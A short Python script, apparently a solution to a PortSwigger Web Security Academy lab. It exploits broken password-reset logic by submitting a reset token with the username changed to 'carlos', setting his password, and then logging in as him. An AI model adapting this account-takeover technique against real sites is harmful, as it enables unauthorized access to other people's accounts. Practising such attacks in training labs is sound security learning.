import requests

session = requests.session()
url = 'https://0a1b00770311657c807af34b00290025.web-security-academy.net/forgot-password?temp-forgot-password-token=yx4de6893y2lpr4w6k1v5lszyivg3kms'

payload = {
    'new-password': 'peter',
    'confirm-new-password': 'peter',
    'username': 'carlos',
    'temp-forgot-password-token': 'yx4de6893y2lpr4w6k1v5lszyivg3kms'
}

response = session.post(url, data=payload)
# print(response.text)
login_creds = {
    'username': 'carlos',
    'password': 'peter'
}
r = session.post('https://0a1b00770311657c807af34b00290025.web-security-academy.net/login', data=login_creds)
print(r.text)